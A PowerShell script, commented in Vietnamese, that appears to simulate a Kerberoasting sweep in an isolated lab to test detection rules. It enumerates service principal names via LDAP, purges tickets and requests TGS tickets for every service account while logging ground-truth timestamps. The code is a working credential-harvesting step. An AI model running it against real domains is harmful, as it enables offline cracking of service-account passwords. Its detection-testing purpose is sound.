<#
.SYNOPSIS
    attack_kerberoast_sweep_multi_spn.ps1
    Kich ban 2D (sweep): Kerberoasting quet nhieu SPN - 1 tai khoan bi chiem (ví dụ BS_BacSi001) xin ve TGS
    cho tat ca tai khoan dich vu co SPN trong mien, trong mot cua so ngan.
    Day la hanh vi kerberoast dien hinh (enumerate SPN -> xin ve hang loat de crack offline).
.NOTES
    Lab co lap. MITRE: T1558.003.
    Vi sao co pha nay: lab co cac tai khoan dich vu RC4+AES (SVC_PACS_Imaging, SVC_HIS_Report, SVC_Backup_SQL,
    SVC_HIS_Database) lam dich sweep. Sweep tao ra nhieu SPN rieng biet do cung 1 client xin trong cua so -> la
    tin hieu ma SC2-V3 (value_count theo ServiceName, group-by TargetUserName) bat duoc, con HIS hop le chi xin 1 SPN.
    Khong gom SVC_LIS_Lab (tai khoan legacy chi RC4, la dich pha 2A): ve cua no la 0x17 nen bi V1 bat, de trong
    sweep se lam ban lap luan "2D vuot qua V1".
    Ky thuat: .NET KerberosRequestorSecurityToken xin ve TGS cho tung SPN (native, khong can Rubeus).
    Moi SPN sinh 1 Event 4769 tren DC01 (ServiceName = tai khoan dich vu, TargetUserName = client dang xin).
    Chi tiet: xem docs/PROVENANCE_detection_rules.md.
#>

param(
    # Nen truyen tay trong lab. Neu khong truyen, script tu quet SPN qua LDAP (adsisearcher):
    #   - Truy van (servicePrincipalName=*) sinh 1644 tren DC, co the khop SC1-V4 nhung nam ngoai cua so SC1
    #     -> thanh FP gia cua SC1 (vi --match-scenario gan nham). Truyen -Spns thi khong quet LDAP, het van de nay.
    #   - Quet (objectCategory=user)(servicePrincipalName=*) con tra ve krbtgt (kadmin/changepw); V2 loai krbtgt nen khong lam sai so dem, nhung truyen -Spns thi khoi dinh toi.
    [string[]]$Spns = @()
)

$ErrorActionPreference = "SilentlyContinue"

$GtFile = "C:\ground_truth.csv"
if (-not (Test-Path $GtFile)) { "timestamp,scenario,phase" | Set-Content -Path $GtFile -Encoding UTF8 }

# 1. Liet ke SPN: do quet AD tim moi tai khoan user co servicePrincipalName (buoc "discovery" cua kerberoast).
if (-not $Spns -or $Spns.Count -eq 0) {
    $searcher = [adsisearcher]"(&(objectCategory=user)(servicePrincipalName=*))"
    $searcher.PageSize = 200
    $null = $searcher.PropertiesToLoad.Add("serviceprincipalname")
    $found = @()
    foreach ($r in $searcher.FindAll()) {
        foreach ($spn in $r.Properties["serviceprincipalname"]) { $found += [string]$spn }
    }
    $Spns = $found | Sort-Object -Unique
}

if (-not $Spns -or $Spns.Count -eq 0) {
    Write-Warning "Khong tim duoc SPN nao. Kiem quyen doc LDAP, hoac truyen tay -Spns. Khong xin ve."
    return
}

"$(Get-Date -Format 'o'),SC2-2D,START" | Add-Content -Path $GtFile
Write-Host "[*] [SC2-2D SWEEP] Kerberoast quet $($Spns.Count) SPN tu tai khoan hien tai." -ForegroundColor Cyan
Write-Host "    bat dau: $(Get-Date -Format 'o')" -ForegroundColor Yellow

Add-Type -AssemblyName System.IdentityModel
klist purge | Out-Null   # xoa ve cu de moi SPN deu sinh TGS-REQ moi (4769)
foreach ($spn in $Spns) {
    try {
        $token = New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList $spn
        Write-Host "    + Xin ve TGS cho $spn" -ForegroundColor Gray
    } catch {
        Write-Host "    - Khong xin duoc ve cho $spn (bo qua)" -ForegroundColor DarkGray
    }
    Start-Sleep -Milliseconds 300   # giu nhip, van nam gon trong 1 cua so V3
}

"$(Get-Date -Format 'o'),SC2-2D,END" | Add-Content -Path $GtFile
Write-Host "    ket thuc: $(Get-Date -Format 'o')" -ForegroundColor Yellow
Write-Host "[+] [SC2-2D] Xong. DC01 -> Security -> nhieu Event 4769 cung TargetUserName, ServiceName khac nhau (= sweep)." -ForegroundColor Green
